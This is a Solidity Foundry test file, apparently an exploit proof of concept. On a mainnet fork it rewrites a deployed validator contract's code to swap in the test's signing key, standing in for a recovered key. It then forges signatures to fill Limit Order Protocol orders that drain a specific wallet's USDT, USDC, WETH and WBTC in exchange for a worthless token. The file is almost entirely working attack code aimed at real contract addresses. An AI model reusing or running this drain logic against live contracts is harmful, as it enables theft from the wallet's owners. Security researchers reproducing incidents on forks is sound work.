pragma solidity ^0.8.20;
interface Vm{function createSelectFork(string calldata,uint256) external returns(uint256);function envString(string calldata) external returns(string memory);function addr(uint256) external returns(address);function sign(uint256,bytes32) external returns(uint8,bytes32,bytes32);function startPrank(address,address) external;function stopPrank() external;function expectRevert() external;function etch(address,bytes calldata) external;}
struct Order{uint256 salt;uint256 maker;uint256 receiver;uint256 makerAsset;uint256 takerAsset;uint256 makingAmount;uint256 takingAmount;uint256 makerTraits;}
interface LOP{function hashOrder(Order calldata) external view returns(bytes32);function fillContractOrder(Order calldata,bytes calldata,uint256,uint256) external returns(uint256,uint256,bytes32);}
interface W1{function isValidSignature(bytes32,bytes calldata) external view returns(bytes4);}
interface T20{function balanceOf(address) external view returns(uint256);}
contract Junk{mapping(address=>uint256) public balanceOf;function mint(address a) external{balanceOf[a]=1e30;}function transferFrom(address a,address b,uint256 v) external returns(bool){balanceOf[a]-=v;balanceOf[b]+=v;return true;}}
contract T{
 Vm constant vm=Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
 address constant V=0x0c1F853649Bb66c14864D73F1e3b616Ff0Ef43D1;address constant W=0x724c1Cb224a93f352abD6EEF79Aa1044A1AcFFD4;
 LOP constant L=LOP(0x111111125421cA6dc452d289314280a0f8842A65);address constant ME=address(0xBEEF);
 address constant S=0x690441F9B0B8cC61fa1DC8b56c23504B6f536e24;
 event log_named_uint(string,uint256);event log_named_bytes(string,bytes);uint256 constant K=0xA11CE;Junk j;uint256 public swaps;
 function setUp() public{vm.createSelectFork(vm.envString("RPC"),26732540);j=new Junk();j.mint(ME);
  // the key fixed in the validator's code is replaced by the test's key, as a recovered key would be
  bytes memory c=V.code;bytes20 a=bytes20(S);bytes20 b=bytes20(vm.addr(K));
  for(uint256 i;i+20<=c.length;i++){bool m=true;for(uint256 q;q<20;q++)if(c[i+q]!=a[q]){m=false;break;}if(m){for(uint256 q;q<20;q++)c[i+q]=b[q];swaps++;}}
  require(swaps>0);vm.etch(V,c);}
 function sg(uint256 k,bytes32 h,bool pre) internal returns(bytes memory){if(pre)h=keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32",h));(uint8 v,bytes32 r,bytes32 s)=vm.sign(k,h);return abi.encodePacked(v,r,s);}
 function take(address t,uint256 k,bool ok) internal{uint256 amt=T20(t).balanceOf(W);uint256 b0=T20(t).balanceOf(ME);
  Order memory o=Order(uint160(t),uint160(W),0,uint160(t),uint160(address(j)),amt,1,1<<254);bytes32 h=L.hashOrder(o);
  bool pre=true;if(ok){try W1(W).isValidSignature(h,sg(k,h,true)) returns(bytes4 m){pre=m==0x1626ba7e;}catch{pre=false;}}
  bytes memory s=sg(k,h,pre);if(!ok)vm.expectRevert();vm.startPrank(ME,ME);L.fillContractOrder(o,s,amt,1<<255);vm.stopPrank();
  if(ok){emit log_named_uint(pre?"eth_sign":"plain",T20(t).balanceOf(ME)-b0);require(T20(t).balanceOf(ME)-b0>=amt-1);}}
 function testForged() public{take(0xdAC17F958D2ee523a2206206994597C13D831ec7,K,true);take(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48,K,true);take(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2,K,true);take(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599,K,true);}
 function testOtherKey() public{take(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48,0xBAD,false);}
}
